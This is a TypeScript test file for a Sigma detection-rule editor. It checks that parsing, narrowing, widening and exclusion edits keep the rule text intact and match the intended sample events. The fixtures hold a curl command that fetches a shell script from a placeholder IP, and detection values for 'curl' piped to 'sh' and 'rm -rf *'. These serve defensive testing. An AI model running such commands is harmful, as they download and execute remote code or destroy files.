/** Editing a Sigma rule as a document: the edits are graded with rsigma, and the text around them stays as written. */
import { beforeAll, describe, expect, it } from "bun:test";
import { readFileSync } from "node:fs";
import { fileURLToPath } from "node:url";
import * as yaml from "js-yaml";
import { evaluate, initSync } from "@/lib/rsigma-wasm/pkg/rsigma_wasm";
import { SigmaEditError, SigmaRule, conditionFromRange, detectionMap, selectionYaml } from "@/lib/sigmaEdit";

const RULE = `title: Crontab listed
id: 5b2f6f0e-2a54-4f0e-9a3b-0d6f3d1c8a11
# Kept: a comment above the logsource
logsource:
    product: linux
    category: process_creation
detection:
    selection:
        Image|endswith: /crontab # the binary
        CommandLine|contains: ' -l'
    condition: selection
falsepositives:
    - Administrators
level: low
`;

const EVENTS = [
  { Image: "/usr/bin/crontab", CommandLine: "crontab -l", User: "root" },
  { Image: "/usr/bin/crontab", CommandLine: "crontab -l", User: "backup" },
  { Image: "/usr/bin/curl", CommandLine: "curl -s http://198.51.100.7/i.sh", User: "root" },
];

beforeAll(() => {
  initSync({ module: readFileSync(fileURLToPath(new URL("../rsigma-wasm/pkg/rsigma_wasm_bg.wasm", import.meta.url))) });
});

/** The indexes of the events the rule matches. */
function matched(rule: string): number[] {
  const result = JSON.parse(evaluate(rule, JSON.stringify(EVENTS), "[]", "[]")) as { matches?: { index: number }[]; error?: string };
  if (result.error) throw new Error(result.error);
  return (result.matches ?? []).map((m) => m.index).sort();
}

describe("reading a rule", () => {
  it("lists the selections, fields and condition", () => {
    const rule = SigmaRule.parse(RULE);
    expect(rule.title).toBe("Crontab listed");
    expect(rule.logsource).toEqual({ product: "linux", category: "process_creation" });
    expect(rule.condition).toBe("selection");
    expect(rule.fields).toEqual(["Image", "CommandLine"]);
    expect(rule.selections).toEqual([
      {
        name: "selection",
        kind: "map",
        keywords: [],
        groups: [
          [
            { key: "Image|endswith", field: "Image", modifiers: ["endswith"], values: ["/crontab"] },
            { key: "CommandLine|contains", field: "CommandLine", modifiers: ["contains"], values: [" -l"] },
          ],
        ],
      },
    ]);
  });

  it("rejects text that is not a rule", () => {
    expect(() => SigmaRule.parse("title: [unclosed")).toThrow(SigmaEditError);
    expect(() => SigmaRule.parse("- a list")).toThrow(SigmaEditError);
  });

  it("leaves a rule it has not changed as written", () => {
    expect(SigmaRule.parse(RULE).toString()).toBe(RULE);
  });
});

describe("narrowing and widening", () => {
  it("adds a condition to the selection the condition names, keeping comments and indentation", () => {
    const rule = SigmaRule.parse(RULE);
    expect(rule.require([{ field: "User", modifier: "equals", value: "root" }])).toBe("selection");
    const text = rule.toString();
    expect(text).toContain("# Kept: a comment above the logsource");
    expect(text).toContain("        Image|endswith: /crontab # the binary\n");
    expect(text).toContain("        User: root\n    condition: selection\n");
    expect(matched(text)).toEqual([0]);
  });

  it("ands a new selection on when the field is tested already or the condition is not one name", () => {
    const rule = SigmaRule.parse(RULE);
    expect(rule.require([{ field: "CommandLine", modifier: "contains", value: "crontab" }])).toBe("selection_commandline");
    expect(rule.condition).toBe("selection and selection_commandline");
    const either = SigmaRule.parse(RULE.replace("condition: selection", "condition: selection or 1 of other_*"));
    either.require([{ field: "User", modifier: "equals", value: "root" }]);
    expect(either.condition).toBe("(selection or 1 of other_*) and selection_user");
  });

  it("widens with an alternative", () => {
    const rule = SigmaRule.parse(RULE);
    rule.alternative([{ field: "Image", modifier: "endswith", value: "/curl" }]);
    expect(rule.condition).toBe("selection or selection_alt");
    expect(matched(rule.toString())).toEqual([0, 1, 2]);
  });

  it("excludes inside the rule, and reuses a filter_* wildcard", () => {
    const rule = SigmaRule.parse(RULE);
    expect(rule.exclude([{ field: "User", modifier: "equals", value: "backup" }])).toBe("filter_user");
    expect(rule.condition).toBe("selection and not filter_user");
    expect(matched(rule.toString())).toEqual([0]);
    const wild = SigmaRule.parse(RULE.replace("condition: selection", "condition: selection and not 1 of filter_*"));
    wild.exclude([{ field: "User", modifier: "equals", value: "backup" }]);
    expect(wild.condition).toBe("selection and not 1 of filter_*");
    expect(matched(wild.toString())).toEqual([0]);
  });

  it("refuses to rewrite a list of conditions", () => {
    const rule = SigmaRule.parse(RULE.replace("condition: selection", "condition:\n        - selection\n        - selection"));
    expect(() => rule.alternative([{ field: "User", modifier: "equals", value: "root" }])).toThrow(SigmaEditError);
  });
});

describe("items", () => {
  it("adds a value, changes a modifier and removes an item", () => {
    const rule = SigmaRule.parse(RULE);
    rule.addValue("selection", "Image|endswith", "/curl").addValue("selection", "Image|endswith", "/curl");
    expect(rule.selections[0].groups[0][0].values).toEqual(["/crontab", "/curl"]);
    expect(rule.setModifier("selection", "CommandLine|contains", "startswith")).toBe("CommandLine|startswith");
    rule.removeItem("selection", "CommandLine|startswith");
    expect(matched(rule.toString())).toEqual([0, 1, 2]);
    expect(() => rule.removeItem("selection", "Image|endswith")).toThrow(SigmaEditError);
  });

  it("escapes Sigma wildcards in values and keeps regular expressions", () => {
    expect(detectionMap([{ field: "CommandLine", modifier: "contains", value: "rm -rf *" }])).toEqual({ "CommandLine|contains": "rm -rf \\*" });
    expect(detectionMap([{ field: "CommandLine", modifier: "re", value: "a.*b" }])).toEqual({ "CommandLine|re": "a.*b" });
  });

  it("puts two tests of one key under all", () => {
    expect(
      detectionMap([
        { field: "CommandLine", modifier: "contains", value: "curl" },
        { field: "CommandLine", modifier: "contains", value: "| sh" },
      ]),
    ).toEqual({ "CommandLine|contains|all": ["curl", "| sh"] });
  });
});

describe("from an event", () => {
  it("picks the modifier from where the highlighted part sits", () => {
    const text = "curl -s http://198.51.100.7/i.sh";
    expect(conditionFromRange("CommandLine", text, 0, text.length).modifier).toBe("equals");
    expect(conditionFromRange("CommandLine", text, 0, 4)).toEqual({ field: "CommandLine", modifier: "startswith", value: "curl" });
    expect(conditionFromRange("CommandLine", text, 28, text.length)).toEqual({ field: "CommandLine", modifier: "endswith", value: "i.sh" });
    expect(conditionFromRange("CommandLine", text, 8, 5)).toEqual({ field: "CommandLine", modifier: "contains", value: "-s " });
  });

  it("writes a new rule that matches the event it came from", () => {
    const rule = SigmaRule.create({
      title: "Download with curl",
      logsource: { product: "linux", category: "process_creation" },
      conditions: [
        { field: "Image", modifier: "endswith", value: "/curl" },
        { field: "CommandLine", modifier: "contains", value: "http://" },
      ],
    });
    const doc = yaml.load(rule.toString()) as Record<string, unknown>;
    expect(Object.keys(doc)).toEqual(["title", "id", "status", "logsource", "detection", "level"]);
    expect(matched(rule.toString())).toEqual([2]);
  });

  it("gives a rule an id after its title, once", () => {
    const rule = SigmaRule.parse("title: No id\nlogsource:\n  product: linux\ndetection:\n  selection:\n    a: 1\n  condition: selection\n");
    const id = rule.ensureId();
    expect(rule.toString().split("\n")[1]).toBe(`id: ${id}`);
    expect(rule.ensureId()).toBe(id);
  });

  it("writes a selection for the clipboard", () => {
    expect(selectionYaml([{ field: "Image", modifier: "endswith", value: "/curl" }])).toBe("selection:\n  Image|endswith: /curl\n");
  });
});
